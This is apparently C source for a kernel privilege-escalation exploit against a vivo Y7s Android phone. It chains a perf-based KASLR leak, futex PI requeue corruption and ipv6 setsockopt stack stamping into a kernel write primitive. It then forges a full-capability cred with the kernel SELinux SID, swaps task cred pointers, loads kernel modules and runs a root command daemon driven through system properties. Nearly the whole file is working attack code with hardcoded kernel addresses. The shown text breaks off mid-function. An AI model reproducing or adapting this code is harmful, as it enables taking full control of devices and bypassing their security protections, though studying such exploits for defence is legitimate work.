/* g4_root_y7s.c — vivo Y7s (PD1913F / MT6768 / 4.14.186-g42c8c426e-dirty)
 * G3 STAGE ONLY: misc_list hijack write primitive ("GhostLock RA-8").
 *
 * WHAT THIS BINARY DOES (and nothing else)
 *   [0] perf SAMPLE_IP -> KASLR slide                       (per-boot)
 *   [1] 3-thread GhostLock on futex PI requeue              (canary-proven)
 *   [2] perf SP sampling -> victim kernel-stack base        (X70-ported)
 *   [3] one ipv6 greqs stamp (264 B, reject-by-construction)
 *   [4] sched_setattr(victim, SCHED_NORMAL) -> __rt_mutex_adjust_pi
 *         -> rt_mutex_adjust_prio_chain -> rb_erase_cached
 *         -> *(A)=R ; *(R)=A-8   with A = &misc_list
 *   [5] open("/dev/ion") -> misc_open walks our forged miscdevice
 *   [6] verdict via VFS-level probes (mmap -> -ENODEV) + log + park
 *
 * WHAT IT DELIBERATELY DOES NOT DO
 *   no cred patch, no kread/kwrite bridge, no init_module, no selinux,
 *   no heal of misc_list (impossible without a write primitive - see doc).
 *
 * HARD RULE: the terminal state of a HIT is "misc_list.head.next points into
 * a parked thread's kernel stack".  The device MUST be rebooted immediately
 * after the verdict; no second kernel experiment on the same boot.
 *
 * Build (zero warnings required):
 *   clang --target=aarch64-linux-android24 -O2 -Wall -o bin/g4y7s_g3 \
 *         src/g4_root_y7s.c
 *
 * Offsets, their evidence and the failure mode of every stamped byte:
 *   notes/G3-DESIGN-Y7S.md  (window table == src/g3_layout_y7s.h table)
 */
#define _GNU_SOURCE

#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/perf_event.h>
#include <netinet/in.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/klog.h>
#include <sys/mman.h>
#include <sys/mount.h>
#include <sys/prctl.h>
#include <sys/system_properties.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <time.h>
#include <unistd.h>

#include "target_y7s.h"
#include "g3_layout_y7s.h"

/* ------------------------------------------------------------------ */
/* futex ABI (mainline values; identical on X70 and y7s)              */
/* ------------------------------------------------------------------ */
#ifndef FUTEX_PRIVATE_FLAG
#define FUTEX_PRIVATE_FLAG      128
#endif
#define FUTEX_WAIT_REQUEUE_PI   11
#define FUTEX_CMP_REQUEUE_PI    12
#define FUTEX_LOCK_PI            6
#define FUTEX_UNLOCK_PI          7
#define FUTEX_WAKE               1
#define OP_PRIV(op)             ((op) | FUTEX_PRIVATE_FLAG)

#define ROUTE_WAIT_SECONDS       2
#define ROUTE_TRIES             32
#define STAMP_WAIT_MS        20000
#define KSP_WALL_MS          12000
#define KSP_NEED_AGREE           8

/* arm64 4.14 does not expose __NR_sched_setattr in old headers */
#ifndef __NR_sched_setattr
#define __NR_sched_setattr     274
#endif
/* bionic defines this as 46 (the 42..46 socket-option family shares the
 * struct group_source_req / 264-byte copy); the fallback stays in the family. */
#ifndef MCAST_JOIN_SOURCE_GROUP
#define MCAST_JOIN_SOURCE_GROUP 46
#endif

#define G3_DEV_NODE        "/dev/ion"
#define G3_DEV_MINOR       126u
#define G3_LOG_DEFAULT     "/data/local/tmp/g4y7s_g3.log"

/* ION_IOC_FREE of this kernel: _IOWR('I', 1, 4 bytes) — read straight out of
 * ion_ioctl (0xffffff8008cb8170: mov w8,#0x4901; movk w8,#0xc004,lsl#16).
 * Only used as a *secondary* probe: a known cmd reaches the real driver, while
 * the forged fops (unlocked_ioctl == 0) short-circuits in vfs_ioctl. */
#define G3_ION_PROBE_CMD  0xC0044901u

/* ---- G4 phase-2: the cred route -----------------------------------
 * The write primitive can only store *pointer shaped* values (the stored
 * value is also dereferenced as rb_parent), so cred fields such as
 * cap_permitted = 0x3fffffffff cannot be written one by one.  The route is
 * therefore: park a 264-byte fake cred in a stack window (--cred-stamp),
 * then redirect the cred pointers of a live task (--carrier) onto it.
 * Offsets verified against the relocated init_cred image (see
 * notes/G4-ROOT-ROUTE-20261127.md): uid@4 .. fsgid@0x20, securebits@0x24,
 * caps@0x28..0x50, security@0x78, user@0x80, user_ns@0x88, group_info@0x90.
 */
#define G3_CAP_FULL        0x0000003FFFFFFFFFULL  /* CAP_LAST_CAP == 37      */
#define G3_CRED_SEC_OFF    0xB0u   /* fake task_security_struct, after cred */
#define G3_CRED_SEC_SID    1u      /* SECINITSID_KERNEL: LSM says yes to all */
#define Y7S_ROOT_USER      0xFFFFFF8009E0A968ULL  /* init_cred.user (root_user) */
#define Y7S_INIT_USER_NS   0xFFFFFF8009E0A7B0ULL
#define Y7S_INIT_GROUPS    0xFFFFFF8009E0BFB0ULL  /* init_cred.group_info     */
#define Y7S_BOOTID_DATA    0xFFFFFF8009EAA630ULL  /* live ctl_table .data     */
#define Y7S_TASK_REAL_CRED 0x640ULL  /* copy_creds: *(current+1600) */
#define Y7S_TASK_CRED      0x800ULL  /* copy_creds: *(p+2048)       */
#define G3_GO_FILE         "/data/local/tmp/y7s.go"
#define G3_PROOF_FILE      "/data/local/tmp/y7s_root_proof.txt"

/* ------------------------------------------------------------------ */
/* state                                                              */
/* ------------------------------------------------------------------ */
static uint32_t f_wait, f_pi_target, f_pi_chain;
static atomic_int waiter_ready, waiter_waiting, owner_armed, owner_chain_done;
static atomic_int requeue_complete, waiter_wait_ok;
static atomic_int g_victim_tid;
static atomic_int g_stamp_done;      /* 0 = idle, 1 = stamped+parked, 2 = abort */
static atomic_int g_geo_pub;         /* victim -> main: geometry published    */
static atomic_int g_geo_verdict;     /* main -> victim: 1 approve, -1 reject  */
static atomic_int g_stamp_rc;        /* setsockopt() rc, logged by main       */
static atomic_int g_stamp_errno;     /* setsockopt() errno, logged by main     */
/* staging telemetry: the victim thread must not log between the futex calls
 * and the stamp (a write() would descend through the window), so it parks the
 * numbers here and main prints them afterwards. */
static atomic_int g_stage_lock_errno;   /* errno of the victim's LOCK_PI(chain) */
static atomic_int g_stage_wait_ret;     /* WAIT_REQUEUE_PI return value        */
static atomic_int g_stage_wait_errno;   /* ... and its errno                   */
static atomic_int g_stage_gates;        /* 1 = all gates ok, else packed codes */

static int g_w8_mode;                /* G4 write8 mode: no misc_list touch */
static uint64_t g_w8_target;
/* G4-WPTR: the "left-child erase" form.
 *   node->rb_right = 0            -> __rb_erase_augmented takes the
 *                                    "!child" branch: *(L) = pc  (L = rb_left)
 *                                    and *(parent+8) = L, parent = pc & ~3
 *   node->rb_left  = L            -> L is the write target
 *   node->pc       = X            -> the value written back (X & ~3 == parent)
 * so one trigger stores the pointer X at L and nothing else outside the
 * window except *(X+8) = L (the parent slot the erase has to bump). */
static int g_keeper;                 /* stay resident after the trigger */
static int g_wptr_mode;
static uint64_t g_wptr_x;            /* value to store (static addr + slide) */
static uint64_t g_wptr_l;            /* target address (static addr + slide) */
static uint64_t g_slide;
static uint64_t g_misc_list;         /* A: runtime address of misc_list       */
static struct g3_geo g_geo;          /* filled by the victim after the probe  */
static FILE *g_log;

/* --carrier: stage the ghost and stop before the stamp, so the kernel's own
 *   waiter->task (== this thread's task_struct) stays in the window.  That is
 *   the only cheap task_struct leak we have: the kernel writes it for us.
 * --cred-stamp: probe, then one stamp of a cred image, then park.  No futex at
 *   all, so nothing kernel-owned is left pointing at the window.
 * --rawx/--rawl: the wptr value/target are already runtime addresses. */
static int g_carrier_mode;
static int g_cred_mode;
static int g_raw_x, g_raw_l;
static volatile int g_go;            /* userspace-only handover to the carrier */
static uint64_t g_carrier_slot;      /* copy_sp + 0xF0 == waiter->task         */
static uint64_t g_fake_cred;         /* W of the --cred-stamp window           */
static atomic_int g_carrier_ready;
static atomic_int g_cred_ready;
static atomic_int g_cred_rc;         /* 1 ok, 0 bad errno, -1 probe, -2 socket */
/* --target: spawn "y7stgt" as the LAST thread of the process so that it is the
 * tail of init_task.tasks, then leak its task_struct from the list and swap its
 * cred pointers.  The thread itself never enters the kernel before the swap. */
/* setsp_probe() may stamp one image from its own frame (see the note at the
 * end of setsp_probe): the copy window depends on the calling frame. */
static const unsigned char *g_final_image;
static int g_final_patch_off;    /* field to set to W + patch_base */
static int g_final_patch_base;
static atomic_int g_final_rc;    /* 1 = -1/EADDRNOTAVAIL as expected */
static atomic_int g_final_errno;
static int g_spawn_target;
static int g_rootd_mode;
static int g_act_mode;
/* The daemon starts life as plain shell, so it can open the loop image before
 * the cred swap; after the swap it cannot even open shell_data_file, but
 * LOOP_SET_FD only needs the fd. */
static int g_img_fd = -1;
static int g_uid0_mode;      /* patch our own cred's uid fields instead of swapping to init_cred */
static int g_fork_after = 300;   /* seconds; fork even if the go file stays invisible */
static char g_target_comm[16] = "y7stgt";

static void carrier_child(void);

/* ------------------------------------------------------------------ */
/* logging: terminal + file (the file is the evidence)                */
/* ------------------------------------------------------------------ */
static void lg(const char *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    vfprintf(stderr, fmt, ap);
    va_end(ap);
    if (g_log) {
        va_start(ap, fmt);
        vfprintf(g_log, fmt, ap);
        va_end(ap);
    }
}

static void lg_sync(void)
{
    fflush(stderr);
    if (g_log) {
        fflush(g_log);
        (void)fsync(fileno(g_log));
    }
}

static uint64_t mono_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000ULL + (uint64_t)ts.tv_nsec / 1000000ULL;
}

static long futex_op(uint32_t *uaddr, int op, uint32_t val, void *timeout,
                     uint32_t *uaddr2, uint32_t val2)
{
    return syscall(SYS_futex, uaddr, op, val, timeout, uaddr2, val2);
}

static long perf_open_raw(struct perf_event_attr *a, pid_t pid, int cpu,
                          int gfd, unsigned long fl)
{
    return syscall(SYS_perf_event_open, a, pid, cpu, gfd, fl);
}

/* ------------------------------------------------------------------ */
/* [0] KASLR slide from perf SAMPLE_IP (canary-proven on this device)  */
/* ------------------------------------------------------------------ */
static int perf_kaslr_probe(int verbose_only)
{
    struct perf_event_attr a;
    void *ring;
    volatile struct perf_event_mmap_page *mp;
    size_t pgsz;
    uint64_t min_ip = ~0ULL;
    uint64_t tail = 0;
    int samples = 0;
    int fd, i;

    memset(&a, 0, sizeof(a));
    a.size = sizeof(a);
    a.type = PERF_TYPE_SOFTWARE;
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 1000;
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID;
    a.exclude_kernel = 0;
    a.disabled = 0;
    a.watermark = 1;
    a.wakeup_watermark = 1;

    errno = 0;
    fd = (int)perf_open_raw(&a, 0, -1, -1, 0);
    if (fd < 0) {
        lg("[perf] open errno=%d (%s)\n", errno,
           errno == EACCES ? "RESTRICT hardgate -> STOP, back to static"
                           : "unexpected -> STOP");
        return -1;
    }
    lg("[perf] open fd=%d ok\n", fd);
    if (verbose_only) { close(fd); return 0; }

    pgsz = (size_t)sysconf(_SC_PAGESIZE);
    ring = mmap(NULL, 3 * pgsz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (ring == MAP_FAILED) {
        lg("[perf] mmap errno=%d\n", errno);
        close(fd);
        return -1;
    }
    mp = (volatile struct perf_event_mmap_page *)ring;

    for (i = 0; i < 400 && samples < 64; i++) {
        struct timespec t = {0, 400000};
        uint64_t head;
        unsigned char *base = (unsigned char *)ring + pgsz;
        uint64_t mask = (2 * pgsz) - 1;
        (void)nanosleep(&t, NULL);
        __sync_synchronize();
        head = mp->data_head;
        __sync_synchronize();
        while (tail != head) {
            uint64_t off = tail & mask;
            struct { uint32_t type; uint16_t misc; uint16_t size; } h;
            memcpy(&h, base + off, sizeof(h));
            if (h.size < sizeof(h)) break;
            if (off + h.size > 2 * pgsz) break;
            if (h.type == PERF_RECORD_SAMPLE && h.size >= 24) {
                uint64_t ip;
                memcpy(&ip, base + off + 8, 8);
                if ((ip >> 48) == 0xFFFF) {
                    if (ip < min_ip) min_ip = ip;
                    samples++;
                }
            }
            tail += h.size;
        }
        mp->data_tail = tail;   /* without this the ring fills once and the
                                 * kernel drops every later sample */
    }
    munmap(ring, 3 * pgsz);
    close(fd);

    if (!samples) {
        lg("[perf] no kernel samples (exclude_kernel silently filtered?) -> STOP\n");
        return -1;
    }
    {
        uint64_t block = min_ip & ~0x1FFFFFULL;
        uint64_t text = block + 0x80000ULL;
        uint64_t slide = text - KIMAGE_TEXT_BASE_STATIC;
        lg("[perf] samples=%d min_ip=%#llx block=%#llx\n", samples,
           (unsigned long long)min_ip, (unsigned long long)block);
        lg("[perf] runtime _text=%#llx slide=%#llx (%s)\n",
           (unsigned long long)text, (unsigned long long)slide,
           (slide & 0x1FFFFFULL) ? "NOT 2MB-ALIGNED -> reject" : "2MB-aligned ok");
        if (slide & 0x1FFFFFULL) return -1;
        g_slide = slide;
    }
    return 1;
}

/* ------------------------------------------------------------------ */
/* [2] victim kernel-stack base via perf SP sampling                  */
/*     (ported from the X70 pilot; the only y7s-adapted constant is    */
/*      the in-page ceiling 0x3EC0 = 0x4000 - S_FRAME_SIZE(0x140))     */
/* ------------------------------------------------------------------ */
#define REG_SP 31

/* do_ipv6_setsockopt in this build (kernel/vmlinux_y7s_A11.sym); the next
 * symbol is compat_ipv6_setsockopt, so the body spans 0x13F8 bytes. */
#define Y7S_DO_IPV6_SETSOCK_STATIC 0xffffff800906871cULL
#define Y7S_DO_IPV6_SETSOCK_SPAN   0x13F8ULL
/* __arch_copy_from_user is a leaf: it runs with exactly do_ipv6_setsockopt's
 * SP, and that is where the samples actually land (the 264-byte copy is the
 * hot spot), so the copy site is measured through it.  Next symbol:
 * __arch_copy_in_user at 0xffffff8009116c40. */
#define Y7S_COPY_FROM_USER_STATIC  0xffffff80091169c0ULL
#define Y7S_COPY_FROM_USER_SPAN    0x280ULL
#define Y7S_KASLR_MAX              0x40000000ULL
#define Y7S_KASLR_STEP             0x200000ULL
#define SP_MAX                     1024
#define SP_ROUND_ITERS             120000
#define SP_ROUNDS                  40
#define KSP_MIN_HITS               3

/* ------------------------------------------------------------------ */
/* [0]+[2] SLIDE + WINDOW, measured together                           */
/*                                                                     */
/* The thread hammers the exact stamping call (MCAST_JOIN_SOURCE_GROUP */
/* with family 0 -> -EADDRNOTAVAIL) while perf samples its own kernel  */
/* stack.  For the right KASLR slide, every sample that falls inside   */
/* do_ipv6_setsockopt's body shares ONE SP word (the frame is fixed),  */
/* and that SP+0x30 is the copy target W.                              */
/*                                                                     */
/* Two device facts forced the shape of this loop:                     */
/*   - the kernel stops delivering samples after ~170 per event (ring  */
/*     flow control is not honoured for this unattached sw event), so  */
/*     the event is REOPENED every SP_ROUND_ITERS calls;               */
/*   - the "min sample IP" slide estimate is unreliable (it was off by  */
/*     0x1000000 once), so the slide is calibrated against the copy    */
/*     site instead and cross-checked against the panic-pinned waiter  */
/*     distance E-0x1E0.                                               */
/*                                                                     */
/* SAFETY: runs before the futex staging; writes 264 zero bytes at W   */
/* and touches no kernel state.                                        */
/* ------------------------------------------------------------------ */
struct sp_samp {
    uint64_t ip;
    uint64_t sp;
};

static int sp_drain(const unsigned char *base, uint64_t mask, uint64_t *tail,
                    struct sp_samp *out, int *pn, int max, int *p_alien)
{
    volatile struct perf_event_mmap_page *mp =
        (volatile struct perf_event_mmap_page *)(base - (size_t)sysconf(_SC_PAGESIZE));
    uint64_t head;
    size_t pgsz = (size_t)sysconf(_SC_PAGESIZE);
    uint32_t self_tid = (uint32_t)syscall(SYS_gettid);
    uint32_t self_pid = (uint32_t)getpid();
    int n = *pn;

    __sync_synchronize();
    head = mp->data_head;
    __sync_synchronize();
    while (*tail != head && n < max) {
        uint64_t off = *tail & mask;
        unsigned char rec[64];
        size_t first = 2 * pgsz - (size_t)off;
        struct { uint32_t type; uint16_t misc; uint16_t size; } h;
        if (first > sizeof(rec)) first = sizeof(rec);
        memcpy(rec, base + off, first);
        if (first < sizeof(rec)) {
            size_t rest = sizeof(rec) - first;
            if (rest > 2 * pgsz) rest = 2 * pgsz;
            memcpy(rec + first, base, rest);
        }
        memcpy(&h, rec, sizeof(h));
        if (h.size < 8 || h.size > 2 * pgsz) break;     /* corrupt record */
        if (h.type == PERF_RECORD_SAMPLE && h.size >= 48 && h.size <= sizeof(rec)) {
            uint64_t ip, tidw, abi, sp;
            memcpy(&ip, rec + 8, 8);
            memcpy(&tidw, rec + 16, 8);
            memcpy(&abi, rec + 24, 8);
            memcpy(&sp, rec + 32, 8);
            if ((uint32_t)(tidw & 0xFFFFFFFFu) == self_pid &&
                (uint32_t)(tidw >> 32) == self_tid && abi == 2 &&
                sp >= 0xFFFFFF8000000000ULL) {
                out[n].ip = ip;
                out[n].sp = sp;
                n++;
            } else {
                (*p_alien)++;
            }
        }
        *tail += h.size;
    }
    mp->data_tail = *tail;
    *pn = n;
    return n;
}

static int setsp_probe(uint64_t *out_copy_sp)
{
    static struct sp_samp samp[SP_MAX];
    struct perf_event_attr a;
    unsigned char buf[G3_W_SIZE];
    int sock = -1, ns = 0, alien = 0, bad_errno = 0, round, i, rc = -1;
    size_t pgsz;
    uint64_t t0;

    pgsz = (size_t)sysconf(_SC_PAGESIZE);

    sock = socket(AF_INET6, SOCK_DGRAM, 0);
    if (sock < 0) {
        lg("[setsp] socket errno=%d\n", errno);
        return -1;
    }
    memset(buf, 0, sizeof(buf));    /* family 0 -> never walks multicast */

    memset(&a, 0, sizeof(a));
    a.size = sizeof(a);
    a.type = PERF_TYPE_SOFTWARE;
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 1000000;      /* 1 ms of this thread's cpu time */
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_REGS_INTR;
    a.sample_regs_intr = (1ULL << REG_SP) | (1ULL << 32 /*PC*/);
    a.exclude_kernel = 0;
    a.watermark = 1;
    a.wakeup_watermark = 1;

    t0 = mono_ms();
    for (round = 0; round < SP_ROUNDS && ns < SP_MAX; round++) {
        int fd = -1;
        void *ring;
        unsigned char *base;
        uint64_t mask, tail = 0;

        for (i = 0; i < 3 && fd < 0; i++)
            fd = (int)perf_open_raw(&a, 0, -1, -1, 0);
        if (fd < 0) {
            lg("[setsp] perf open errno=%d (round %d)\n", errno, round);
            break;
        }
        ring = mmap(NULL, 3 * pgsz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
        if (ring == MAP_FAILED) {
            lg("[setsp] mmap errno=%d\n", errno);
            close(fd);
            break;
        }
        base = (unsigned char *)ring + pgsz;
        mask = 2 * pgsz - 1;

        for (i = 0; i < SP_ROUND_ITERS && ns < SP_MAX; i++) {
            int j;

            errno = 0;
            j = setsockopt(sock, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP,
                           buf, (socklen_t)sizeof(buf));
            if (j != -1 || errno != EADDRNOTAVAIL) {
                bad_errno++;
                if (bad_errno <= 3)
                    lg("[setsp] setsockopt rc=%d errno=%d (expected -1/%d)\n",
                       j, errno, EADDRNOTAVAIL);
            }
            sp_drain(base, mask, &tail, samp, &ns, SP_MAX, &alien);
        }
        munmap(ring, 3 * pgsz);
        (void)ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
        close(fd);
        if (mono_ms() - t0 > KSP_WALL_MS) {
            lg("[setsp] wall-clock cap at round %d samples=%d\n", round, ns);
            break;
        }
    }
    if (sock >= 0) close(sock);

    if (bad_errno) {
        lg("[setsp] the kernel did not answer -EADDRNOTAVAIL -> STOP\n");
        return -1;
    }
    lg("[setsp] samples=%d (other/foreign=%d) in %llu ms\n", ns, alien,
       (unsigned long long)(mono_ms() - t0));
    if (ns < 32) {
        lg("[setsp] too few samples -> STOP\n");
        return -1;
    }
    /* what did we actually catch? (offsets are from the static _text) */
    {
        uint64_t text = 0xffffff8008080000ULL + g_slide;
        int k;

        for (k = 0; k < 8 && k < ns; k++)
            lg("[setsp]   samp ip=%#llx (text+%#llx) sp_in_page=%#llx\n",
               (unsigned long long)samp[k].ip,
               (unsigned long long)(samp[k].ip - text),
               (unsigned long long)(samp[k].sp & 0x3FFFULL));
    }

    /* --- slide calibration (candidate slides come from the samples) ----
     * The virtual KASLR offset on this device is huge (0x167c600000 = 96 GiB),
     * so scanning a range is pointless: a sample that could be inside
     * do_ipv6_setsockopt implies exactly one 2 MiB-aligned slide.  Derive those
     * candidates and score them by how many samples agree on one SP. */
    {
        uint64_t best_slide = 0, best_sp = 0;
        int best_n = 0, best_bad = 0, runner_up = 0;

        for (i = 0; i < ns; i++) {
            uint64_t cand = (samp[i].ip - Y7S_COPY_FROM_USER_STATIC) & ~0x1FFFFFULL;
            uint64_t lo = Y7S_COPY_FROM_USER_STATIC + cand;
            uint64_t hi = lo + Y7S_COPY_FROM_USER_SPAN;
            uint64_t one = 0;
            int cnt = 0, bad = 0, k;

            if (cand > 0x4000000000ULL) continue;   /* not a plausible slide */
            for (k = 0; k < ns; k++) {
                if (samp[k].ip < lo || samp[k].ip >= hi) continue;
                if (!cnt) one = samp[k].sp;
                else if (samp[k].sp != one) bad++;
                cnt++;
            }
            if (bad) continue;
            if (cnt > best_n) {
                if (best_slide && cand != best_slide && best_n > runner_up)
                    runner_up = best_n;
                best_n = cnt;
                best_slide = cand;
                best_sp = one;
            } else if (cand != best_slide && cnt > runner_up) {
                runner_up = cnt;
            }
        }
        lg("[setsp] best candidate: slide=%#llx hits=%d runner_up=%d sp=%#llx "
           "in-page=%#llx\n",
           (unsigned long long)best_slide, best_n, runner_up,
           (unsigned long long)best_sp,
           (unsigned long long)(best_sp & 0x3FFFULL));
        if (!best_slide || best_n < KSP_MIN_HITS) {
            lg("[setsp] no usable slide candidate (need %d agreeing hits) -> "
               "STOP, nothing written\n", KSP_MIN_HITS);
            return -1;
        }
        if ((uint64_t)runner_up * 3 > (uint64_t)best_n) {
            lg("[setsp] ambiguous winners (%d vs %d) -> STOP\n",
               best_n, runner_up);
            return -1;
        }
        g_slide = best_slide;
        *out_copy_sp = best_sp;
        lg("[setsp] slide=%#llx copy_sp=%#llx hits=%d\n",
           (unsigned long long)g_slide, (unsigned long long)best_sp, best_n);
        (void)best_bad;
    }

    /* --- prove the layout against the panic-pinned waiter ------------- */
    {
        uint64_t w = *out_copy_sp + 0x30ULL;
        uint64_t e = (*out_copy_sp & ~0x3FFFULL) + G3_E_INPAGE;
        uint64_t delta = (e - 0x1E0ULL) - w;

        lg("[setsp] E=%#llx W=%#llx waiter(E-0x1e0)=%#llx delta=%#llx "
           "table=%#llx\n",
           (unsigned long long)e, (unsigned long long)w,
           (unsigned long long)(e - 0x1E0ULL), (unsigned long long)delta,
           (unsigned long long)G3_WAITER_OFF);
        if (delta != (uint64_t)G3_WAITER_OFF) {
            lg("[setsp] GREQS_TO_RT_BASE MISMATCH -> re-derive the slot table; "
               "nothing was written\n");
            return -1;
        }
        if (w + G3_W_SIZE > e) {
            lg("[setsp] window would reach past E -> STOP\n");
            return -1;
        }
    }

    /* --- optional: stamp the caller's image from THIS frame ---------------
     * The copy target is a function of the frame that calls setsockopt, so an
     * image stamped from another function (different frame size, different
     * inlining) does not land on the measured W.  Stamping here guarantees the
     * measured call site and the stamping call site are the same frame. */
    if (g_final_image) {
        int s2 = socket(AF_INET6, SOCK_DGRAM, 0);
        if (s2 >= 0) {
            if (g_final_patch_off > 0) {
                uint64_t v = *out_copy_sp + 0x30ULL + (uint64_t)g_final_patch_base;
                memcpy((void *)(g_final_image + g_final_patch_off), &v, 8);
            }
            errno = 0;
            i = setsockopt(s2, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP,
                           g_final_image, (socklen_t)G3_W_SIZE);
            atomic_store(&g_final_errno, errno);
            atomic_store(&g_final_rc,
                         (i == -1 && errno == EADDRNOTAVAIL) ? 1 : 0);
            close(s2);
            lg("[setsp] image stamped at W=%#llx rc=%d errno=%d\n",
               (unsigned long long)(*out_copy_sp + 0x30ULL),
               atomic_load(&g_final_rc), atomic_load(&g_final_errno));
        } else {
            atomic_store(&g_final_rc, -1);
            lg("[setsp] final socket errno=%d\n", errno);
        }
    }
    rc = 0;
    return rc;
}

/* Reads the boot_id gadget: after *(boot_id .data) = A the file prints the 16
 * bytes at A as a UUID, in memory order.  Returns the first 8 bytes (the payload
 * half; bytes 8..15 are the erase's collateral, i.e. the .data address).
 * Only callable from a thread that may enter the kernel. */
static int gadget_read16(uint64_t *lo, uint64_t *hi)
{
    char b[128];
    char hex[64];
    unsigned char raw[16];
    int fd, n, i, k = 0;
    unsigned int v;

    fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY);
    if (fd < 0) return -1;
    n = (int)read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0) return -1;
    b[n] = 0;
    for (i = 0; i < n && k < 32; i++) {
        char c = b[i];
        if (c == '-' || c == '\n' || c == 0) continue;
        if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') ||
              (c >= 'A' && c <= 'F')))
            return -1;
        hex[k++] = c;
    }
    if (k != 32) return -1;
    for (i = 0; i < 16; i++) {
        if (sscanf(hex + 2 * i, "%2x", &v) != 1) return -1;
        raw[i] = (unsigned char)v;
    }
    if (lo) {
        uint64_t x = 0;
        for (i = 7; i >= 0; i--) x = (x << 8) | raw[i];
        *lo = x;
    }
    if (hi) {
        uint64_t x = 0;
        for (i = 15; i >= 8; i--) x = (x << 8) | raw[i];
        *hi = x;
    }
    return 0;
}

/* --uid0: the same write primitive, but aimed at our *own* cred's uid fields,
 * so the domain stays shell (filesystem works) and only the ownership changes.
 *
 * Why a worker thread: reading task->cred costs the read gadget's collateral
 * write at task+0x808, which is task->fs.  Threads of one process share the
 * cred object, so the leader can pay that price (its fs pointer breaks, it then
 * stops doing path syscalls) while this worker keeps a healthy fs and does the
 * actual work as uid 0. */
static volatile int g_go_worker;
static volatile int g_worker_done;

static void worker_report(const char *what, const char *detail, int err)
{
    int fd = open("/data/local/tmp/y7s_root_out.txt",
                  O_WRONLY | O_CREAT | O_APPEND, 0644);
    char line[512];
    int n;

    if (fd < 0) return;
    n = snprintf(line, sizeof(line), "%s uid=%d euid=%d gid=%d errno=%d %s\n",
                 what, (int)getuid(), (int)geteuid(), (int)getgid(), err,
                 detail ? detail : "");
    (void)!write(fd, line, (size_t)n);
    close(fd);
}

/* Tiny file toolkit: reads /data/local/tmp/y7s_cmd and acts.  This is only how
 * we prove that the uid 0 context can actually reach the filesystem. */
static void worker_cmd_once(void)
{
    char cmd[640], out[1024];
    int fd, n;
    char *arg;

    fd = open("/data/local/tmp/y7s_cmd", O_RDONLY);
    if (fd < 0) return;
    n = (int)read(fd, cmd, sizeof(cmd) - 1);
    close(fd);
    if (n <= 0) return;
    cmd[n] = 0;
    while (n > 0 && (cmd[n - 1] == '\n' || cmd[n - 1] == '\r')) cmd[--n] = 0;

    if (!strncmp(cmd, "cat ", 4)) {
        int src, dst, r;
        char buf[4096];
        arg = cmd + 4;
        src = open(arg, O_RDONLY);
        snprintf(out, sizeof(out), "cat %s", arg);
        if (src < 0) { worker_report("ERR", out, errno); goto done; }
        dst = open("/data/local/tmp/y7s_out.txt",
                   O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (dst < 0) { close(src); worker_report("ERR", "y7s_out", errno); goto done; }
        while ((r = (int)read(src, buf, sizeof(buf))) > 0) {
            if (write(dst, buf, (size_t)r) != r) break;
        }
        close(src);
        close(dst);
        worker_report("OK", out, 0);
    } else if (!strncmp(cmd, "ls ", 3)) {
        worker_report("LS", cmd + 3, 0);
    } else {
        worker_report("UNKNOWN", cmd, 0);
    }
done:
    unlink("/data/local/tmp/y7s_cmd");
    unlink("/data/local/tmp/y7s_cmd.new");      /* no-op guard */
}

/* The module image is read into our address space *before* the cred swap: the
 * swapper has to happen on this very task_struct (a cred pointer swap is per
 * task, threads do not share the field), and the u:r:init:s0 domain this
 * yields cannot open /data/local/tmp.  init_module() takes a user buffer, so
 * the file is only ever read while we are still plain shell. */
static unsigned char *g_modbuf;
static size_t g_modlen;
static const char *g_modpath;

static void load_mod_file(void)
{
    struct stat st;
    ssize_t n;
    int fd;

    if (!g_modpath) return;
    fd = open(g_modpath, O_RDONLY);
    if (fd < 0) {
        lg("[mod] open %s failed errno=%d\n", g_modpath, errno);
        return;
    }
    if (fstat(fd, &st) != 0 || st.st_size <= 0) {
        lg("[mod] stat %s failed errno=%d\n", g_modpath, errno);
        close(fd);
        return;
    }
    g_modbuf = malloc((size_t)st.st_size);
    if (!g_modbuf) { close(fd); return; }
    n = read(fd, g_modbuf, (size_t)st.st_size);
    close(fd);
    if (n != (ssize_t)st.st_size) {
        lg("[mod] short read %zd/%ld\n", n, (long)st.st_size);
        g_modbuf = NULL;
        return;
    }
    g_modlen = (size_t)n;
    lg("[mod] %s: %zu bytes resident in our own memory\n", g_modpath, g_modlen);
}

/* ------------------------------------------------------------------ *
 * Property channel root daemon.
 *
 * The u:r:init:s0 window cannot write /data/local/tmp (fd writes are
 * re-validated against the new sid and denied) and has no socket allows, but
 * init may set *any* property - (allow init property_type (property_service
 * (set))) - and shell may set debug.*:  (allow shell debug_prop
 * (property_service (set))).  So the daemon is driven over debug.y7s.*:
 * shell sets debug.y7s.cmd, the daemon answers with hex chunks in
 * debug.y7s.o<nn> plus a summary in debug.y7s.meta, then clears the command.
 * ------------------------------------------------------------------ */
#define Y7S_PROP_MAX 92

/* Two rootd generations can coexist (each keys off its own namespace), so a
 * newer daemon never fights an older one over the same command property. */
static char g_prop_prefix[24] = "debug.y7s";

static void pname(char *out, int sz, const char *suffix)
{
    snprintf(out, sz, "%s.%s", g_prop_prefix, suffix);
}

static int prop_get_str(const char *name, char *out, int sz)
{
    int n = __system_property_get(name, out);
    if (n < 0) n = 0;
